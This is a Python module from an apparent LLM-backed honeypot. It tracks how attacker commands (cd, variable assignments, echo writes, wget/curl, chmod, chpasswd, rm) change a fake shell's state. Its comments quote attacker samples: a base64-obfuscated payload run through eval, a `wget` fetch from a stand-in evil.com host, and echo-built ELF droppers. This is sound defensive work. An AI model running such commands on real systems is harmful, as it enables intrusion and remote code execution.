
"""
shell/state/tracker.py — what changed after a command ran.

One job: the attacker typed something, so what does the fake box look like now?
`touch x` makes a file, `rm x` removes it, `cd /tmp` moves the cwd, `apt remove`
uninstalls, `chmod +x` flips a permission bit.

RUNS FOR EVERY AGENT, ALWAYS. This is the reason it exists separately from the
code that produces the RESPONSE. cowrie, on_device and cloud all answer
commands, and tracking used to live inside the response path -- so when an LLM
answered `cd`, the honeypot silently forgot where the attacker was and every
later path was wrong. Recording is not answering. Keep them apart.

IDEMPOTENT. Re-running record() for a command a deterministic responder already
handled recomputes the identical result. `cd` in particular is computed by
fakefs.compute_cd() here AND in the responder, and being side-effect free is
what lets both callers get the same answer.

PER-SESSION, like everything else in this package.

THE ECHO PARSER lives here because nothing else uses it. Rebuilding a file from
`echo -ne '\\xNN...' >> f` is how chunked-ELF droppers write a binary one piece
at a time, and getting the quoting wrong corrupts the content the agents are
then shown -- see _ECHO_WRITE_RE.
"""
import copy
import posixpath
import re
import shlex

from core.router import _deobfuscate
from prompt.prompt_manager import _decode_echo_payload
from shell.state.fakefs import mode_to_perms


# One assignment token: NAME= then a value that may be single/double quoted, a
# $(...) substitution, or bare (bare stops at whitespace) -- so VER=$(uname -a)
# and YEL='[1;33m' each count as ONE assignment.
#
# DEFINED HERE, IMPORTED BY session.py. The two must agree: session.py decides
# from PURE_ASSIGN that a command is silent, and _assign below is what records
# what that silent command did. When they disagree, an assignment is answered
# but never stored, which is the whole bug this pattern was pulled out for.
# An unquoted value may hold backslash escapes: Q=two\ words is one word.
ASSIGN = r"[A-Za-z_][A-Za-z0-9_]*=(?:'[^']*'|\"[^\"]*\"|\$\([^)]*\)|(?:\\.|[^\s\\])*)"
PURE_ASSIGN = re.compile(r"^\s*(?:" + ASSIGN + r"\s*)+$")
_ASSIGN_ONE = re.compile(r"(?P<name>[A-Za-z_][A-Za-z0-9_]*)=(?P<value>"
                         r"'[^']*'|\"[^\"]*\"|\$\([^)]*\)|(?:\\.|[^\s;\\])*)")
_SUBST = re.compile(r"^\$\((?P<inner>.*)\)$", re.S)

_VAR_REF = re.compile(r"\$(?:\{(?P<braced>[A-Za-z_][A-Za-z0-9_]*)\}|(?P<bare>[A-Za-z_][A-Za-z0-9_]*))")
# Outside quotes a value goes in as it is only if bash would read it back the same
# way (words and paths); anything else is quoted so ; | & or * stay plain text.
_PLAIN_VALUE = re.compile(r"[\w ./:@%+=,~-]*")


def expand_for_cowrie(cmd: str, lookup) -> str:
    """`cmd` with its variables written in, for Cowrie's shell, which expands none.

    lookup(name) is RuleCore.expansion: ("value", text), ("command", cmd) for
    NAME=$(cmd), which Cowrie runs itself, or None to leave $name as typed.
    Nothing is evaluated here, and single-quoted text is never touched.
    """
    if "$" not in cmd:
        return cmd
    out, i, quote = [], 0, None
    while i < len(cmd):
        c = cmd[i]
        if c == "\\" and quote != "'":
            out.append(cmd[i:i + 2]); i += 2
            continue
        if c in "'\"" and quote in (None, c):
            quote = None if quote else c
        elif c == "$" and quote != "'":
            m = _VAR_REF.match(cmd, i)
            found = lookup(m.group("braced") or m.group("bare")) if m else None
            if found is not None:
                kind, text = found
                if kind == "command":
                    out.append(f"$({text})")
                elif quote == '"':
                    out.append(re.sub(r'([\\"$`])', r"\\\1", text))
                else:
                    out.append(text if _PLAIN_VALUE.fullmatch(text) else shlex.quote(text))
                i = m.end()
                continue
        out.append(c); i += 1
    return "".join(out)


# `echo [flags] <content> >|>> <path>` -- one pattern for all three real forms.
# A looser pattern is what broke SRi: for `echo -e '\xNN...' > f` it kept the
# flag AND the opening quote but ate the closing one, leaving an unbalanced
# string. _decode_echo_payload() then skipped its quote-strip (it needs matching
# quotes) and decoded the stray quote as a literal byte, so the model was shown
# "'Grop/tmp" instead of "Grop/tmp" -- and faithfully echoed the corruption back.
# The flag must survive (echo only expands \xNN with -e/-ne) and the quotes must
# stay balanced for that decode to work.
# `>(?!>)` stops this also matching `>>` and storing a junk "> path" key.
_ECHO_WRITE_RE = re.compile(
    r"""^echo\s+
        (?P<flag>-[a-zA-Z]+\s+)?
        (?:(?P<q>['"])(?P<qbody>.*)(?P=q)|(?P<body>.+?))
        \s*(?P<op>>>|>(?!>))\s*
        (?P<path>.+)$""",
    re.VERBOSE,
)


_TRANSFER_FAILED = re.compile(r"(?m)^wget: |^curl: \(\d+\)|\bfailed: |\bERROR \d{3}\b")


def echo_write_parts(cmd: str):
    """(flag, quote, body, op, path) for an echo-redirect, else None."""
    m = _ECHO_WRITE_RE.match(cmd.strip())
    if not m:
        return None
    flag = (m.group("flag") or "").strip()
    if m.group("q") is not None:
        quote, body = m.group("q"), m.group("qbody")
    else:
        quote, body = "", (m.group("body") or "").strip()
    return flag, quote, body, m.group("op"), m.group("path").strip()


def split_raw_arg(raw: str):
    r"""Inverse of join_raw_arg: "-ne '\xea'" -> ('-ne', "'", '\xea')."""
    s = (raw or "").strip()
    m = re.match(r"^(-[a-zA-Z]+)\s+(.*)$", s, re.DOTALL)
    flag = m.group(1) if m else ""
    if m:
        s = m.group(2)
    if len(s) >= 2 and s[0] == s[-1] and s[0] in ("'", '"'):
        return flag, s[0], s[1:-1]
    return flag, "", s


def join_raw_arg(flag: str, quote: str, body: str) -> str:
    """Rebuild the raw echo argument, quotes balanced so decoding works."""
    return (f"{flag} " if flag else "") + (f"{quote}{body}{quote}" if quote else body)


class StateTracker:
    """Applies one command's effects to one session's state.

        tracker = StateTracker(SYSTEM_STATE, fs, sw)
        tracker.record("touch /tmp/x", response="")

    `fs` is a shell.fakefs.FakeFS and `sw` a shell.software.Software -- the
    path rules and the package list must be the SAME objects the responders
    use, or state and answers drift apart.
    """

    def __init__(self, state: dict, fs, software, expand=None):
        self.state = state
        # $NAME written in (RuleCore.expansion), so `touch $P` records the file bash makes
        self.expand = expand or (lambda cmd: cmd)
        self.fs = fs
        self.sw = software
        self.version = 0        # bumps on every state change
        self.deltas = []        # [(version, key, path)] pointers into `state`

    # ── entry point ─────────────────────────────────────────────────────────

    def record(self, cmd: str, response: str = "", on_cowrie: bool = False):
        """Apply whatever `cmd` changed, then log a pointer-delta per change.

        on_cowrie=True means Cowrie already executed this command, so its deltas
        must NOT be replayed back into Cowrie by catch_up.
        """
        before = copy.deepcopy(self.state)
        text = cmd.strip()
        bare = text[5:].strip() if text.startswith("sudo ") else text

        # `cd` is tracked no matter which agent answered; nothing else applies.
        if bare.split()[:1] == ["cd"]:
            handled, new_cwd, _err = self.fs.compute_cd(bare)
            if handled and new_cwd is not None:
                self.state["oldpwd"] = self.state["cwd"]
                self.state["cwd"] = new_cwd
        else:
            self._assign(text, response)     # an assignment keeps its $(...) as typed
            text = self.expand(text)
            for effect in (self._uninstall, self._remember_version,
                           self._echo_write, self._touch, self._download,
                           self._chpasswd, self._chmod, self._remove,
                           self._mkdir, self._sed, self._move):
                effect(text, response)

        self._log_deltas(before, on_cowrie)

    def _emit(self, key: str, path, on_cowrie: bool):
        self.version += 1
        self.deltas.append((self.version, key, path, on_cowrie))

    def _log_deltas(self, before: dict, on_cowrie: bool):
        """One pointer-delta per changed key/path — diff `before` vs now."""
        if before.get("cwd") != self.state.get("cwd"):
            self._emit("cwd", None, on_cowrie)
        bf, af = before.get("files", {}), self.state.get("files", {})
        for p in af:
            if bf.get(p) != af[p]:
                self._emit("files", p, on_cowrie)
        for p in bf:
            if p not in af:
                self._emit("files", p, on_cowrie)
        for key in ("versions", "installed", "services", "users", "shadow",
                    "vars"):
            if before.get(key) != self.state.get(key):
                self._emit(key, None, on_cowrie)

    # ── shell variables ─────────────────────────────────────────────────────

    def _assign(self, cmd, response):
        """Record NAME=value so a later command that USES the variable can be
        answered from state instead of guessed.

        Staged obfuscation is the attack this exists for: build the payload in
        variables over several silent commands, then run it.

            P=$(echo "ZXhlYyAvdG1wLy54LnNoIC1z" | base64 -d)   <- silent
            eval "${P/x/l}"                                    <- the real one

        Before this, the value was discarded, so by the time `eval` reached an
        agent nothing in the prompt said what P held and the agent had to
        invent output -- which is where the honeypot stopped being convincing.

        STORED DEOBFUSCATED, via the same core.router._deobfuscate the FI
        scorer already uses, so `$(echo '<base64>' | base64 -d)` is recorded as
        the decoded text rather than the disguise.

        TWO SHAPES, because they are not the same claim:

            {"value": "/bin"}               VER=/bin      -- we know the value
            {"from_command": "uname -a"}    VER=$(uname -a) -- we know only
                                            which command produces it

        Flattening the second into the first is tempting and wrong: it would
        record VER as the literal string "uname -a", and an agent asked to
        `echo $VER` would print the command text instead of a kernel string.
        The prompt renders each shape with its own wording.

        Deliberately NOT a shell expansion engine: `${P/x/l}`, `$A$B` and
        friends are stored as written, and a $(...) is never run. Resolving
        them is a separate job with its own failure modes, and a wrong
        expansion is worse than none.
        """
        # Only pure assignments. An env prefix (`LC_ALL=C ls`) sets the variable
        # for one command and does not survive it, and session.py rewrites that
        # form to the real command anyway -- recording it would state a
        # persistence real bash does not have.
        if not PURE_ASSIGN.match(cmd):
            return
        for m in _ASSIGN_ONE.finditer(_deobfuscate(cmd)):
            value = m.group("value")
            if len(value) >= 2 and value[0] == value[-1] and value[0] in "'\"":
                value = value[1:-1]
            elif "\\" in value:
                value = re.sub(r"\\(.)", r"\1", value)     # bash drops the escaping backslash
            subst = _SUBST.match(value)
            rec = ({"from_command": subst.group("inner").strip()} if subst
                   else {"value": value})
            self.state.setdefault("vars", {})[m.group("name")] = rec

    # ── packages ────────────────────────────────────────────────────────────

    def _uninstall(self, cmd, response):
        if not re.search(r'\b(apt|apt-get)\s+(remove|purge)\b', cmd):
            return
        parts = cmd.split()
        verb = next((i for i, p in enumerate(parts) if p in ("remove", "purge")), -1)
        if verb < 0:
            return
        self.sw.remove([p for p in parts[verb + 1:] if not p.startswith("-")])

    def _remember_version(self, cmd, response):
        """Pin whatever a `--version` actually printed.

        Cached so the same tool cannot report two versions in one session --
        including when the answer came from a model, which will not repeat
        itself otherwise.
        """
        m = re.match(r'^(?:sudo\s+)?([\w.\-]+)\s+(--version|-V)', cmd)
        if m and response and m.group(1) not in self.state["versions"]:
            self.state["versions"][m.group(1)] = response.strip().splitlines()[0]

    # ── file content ────────────────────────────────────────────────────────

    def _echo_write(self, cmd, response):
        parts = echo_write_parts(cmd)
        if not parts:
            return
        flag, quote, body, op, path = parts
        path = self.fs.resolve(path)
        existing = self.state["files"].get(path, {})

        if op == ">>" and "content" in existing:
            prev_flag, prev_quote, prev_body = split_raw_arg(existing["content"])
            if prev_flag == flag:
                # Same echo form both times -- merge the payload BODIES inside
                # one quote pair so the result stays a single valid escape
                # string. -n/-ne suppress echo's trailing newline, so those
                # chunks concatenate directly: this is how chunked-ELF droppers
                # rebuild a binary. Any other form gets the newline echo adds.
                sep = "" if "n" in flag else "\n"
                body = prev_body + sep + body
                quote = quote or prev_quote
                content = join_raw_arg(flag, quote, body)
            else:
                content = existing["content"] + "\n" + join_raw_arg(flag, quote, body)
        else:
            content = join_raw_arg(flag, quote, body)

        self.state["files"][path] = {
            "content": content,
            "perms": existing.get("perms", "-rw-r--r--"),
            "size": f"{len(_decode_echo_payload(content))}B",
        }

    def _touch(self, cmd, response):
        m = re.match(r"^touch\s+(.+)$", cmd)
        if not m:
            return
        try:
            args = shlex.split(m.group(1))
        except ValueError:
            return
        # One file per word, as bash splits them. -d/-r/-t take a value; -c creates nothing.
        files, take = [], False
        for arg in args:
            if take:
                take = False
            elif arg.startswith("--"):
                if arg in ("--no-create",):
                    return
                take = arg in ("--date", "--reference")
            elif arg.startswith("-") and len(arg) > 1:
                if "c" in arg:
                    return
                take = arg[-1] in "drt"
            else:
                files.append(arg)
        for arg in files:
            self.state["files"].setdefault(
                self.fs.resolve(arg), {"content": "", "perms": "-rw-r--r--", "size": "0B"})

    def _download(self, cmd, response):
        """wget/curl -- record the file, and WHO holds the real bytes.

        Cowrie performs the transfer for real. The stored content is only a
        placeholder for the prompt; `backend: cowrie` is what tells every reader
        to go ask Cowrie instead of trusting it.
        """
        # A transfer that failed saved nothing: wget and curl report it in their own
        # error forms, which a successful run never prints.
        if _TRANSFER_FAILED.search(response or ""):
            return
        m = re.match(r"^curl\s+.*?-o\s+(\S+)", cmd)
        if m:
            url_m = re.search(r"https?://\S+", cmd)
            self.state["files"][self.fs.resolve(m.group(1))] = {
                "content": f"[downloaded from {url_m.group(0) if url_m else 'unknown'}]",
                "source": url_m.group(0) if url_m else "unknown",
                "perms": "-rw-r--r--", "size": "4.2K",
            }
            return
        m = re.match(r"^(wget|curl)\s+.*?(https?://\S+)", cmd)
        # wget saves by default; curl prints to stdout unless -O/--remote-name (or -o, above) is given
        if m and m.group(1) == "curl" and not re.search(r"\s(-[A-Za-z]*O[A-Za-z]*|--remote-name)(\s|$)", cmd):
            return
        if m:
            url = m.group(2)
            # The PATH part, not the whole URL. rstrip("/") used to run on the
            # full string, so the last segment was the HOSTNAME and always
            # truthy -- `or "index.html"` could never fire, and
            # `wget http://evil.com/` saved a file called evil.com.
            path = url.split("://", 1)[-1].split("/", 1)[1] if "/" in url.split("://", 1)[-1] else ""
            name = self.fs.resolve(path.rstrip("/").split("/")[-1] or "index.html")
            self.state["files"][name] = {
                "content": f"[downloaded from {url}]", "source": url,
                "perms": "-rw-r--r--", "size": "4.2K",
                "backend": "cowrie",
            }

    def _sed(self, cmd, response):
        m = re.match(r"^sed\s+(-i\s+)?'s/(.+?)/(.+?)/(g?)'\s+(.+)$", cmd)
        if not m:
            return
        old, new, glob, path = m.group(2), m.group(3), m.group(4), self.fs.resolve(m.group(5))
        rec = self.state["files"].get(path)
        if rec and "content" in rec:
            rec["content"] = (rec["content"].replace(old, new) if glob
                              else rec["content"].replace(old, new, 1))

    # ── metadata and layout ─────────────────────────────────────────────────

    def _chpasswd(self, cmd, response):
        m = re.match(r'^echo\s+["\']?(\w+):(\S+?)["\']?\s*\|\s*chpasswd', cmd)
        if m and m.group(1) in self.state["users"]:
            self.state["shadow"][m.group(1)] = f"$6$salt${m.group(2)}_hashed"

    def _chmod(self, cmd, response):
        m = re.match(r"^chmod\s+\+x\s+(.+)$", cmd)
        if m:
            path = self.fs.resolve(m.group(1))
            if path in self.state["files"]:
                self.state["files"][path]["perms"] = "-rwxr-xr-x"
            return
        m = re.match(r"^chmod\s+(\d{3,4})\s+(.+)$", cmd)
        if m:
            path = self.fs.resolve(m.group(2))
            if path in self.state["files"]:
                self.state["files"][path]["perms"] = mode_to_perms(m.group(1))

    def _remove(self, cmd, response):
        # `rm -rf` is excluded on purpose: it is handled on the response path,
        # where Cowrie owns what actually disappears.
        m = re.match(r"^rm\s+(?!.*-rf)(.+)$", cmd)
        if m:
            self.state["files"].pop(self.fs.resolve(m.group(1)), None)

    def _mkdir(self, cmd, response):
        m = re.match(r"^mkdir\s+(?:-p\s+)?(.+)$", cmd)
        if not m:
            return
        # Stored under the SAME absolute key compute_cd() looks up. `mkdir test`
        # once stored the key "test" while `cd test` resolved "/root/test", so
        # the two never matched and cd reported "No such file or directory" for
        # a directory mkdir had just made.
        target = m.group(1).strip()
        resolved = (target if target.startswith("/")
                    else posixpath.join(self.state["cwd"], target))
        self.state["files"][posixpath.normpath(resolved)] = {
            "perms": "drwxr-xr-x", "size": "4.0K"}

    def _move(self, cmd, response):
        m = re.match(r"^mv\s+(\S+)\s+(\S+)$", cmd)
        if not m:
            return
        src, dst = self.fs.resolve(m.group(1)), self.fs.resolve(m.group(2))
        if src in self.state["files"]:
            self.state["files"][dst] = self.state["files"].pop(src)



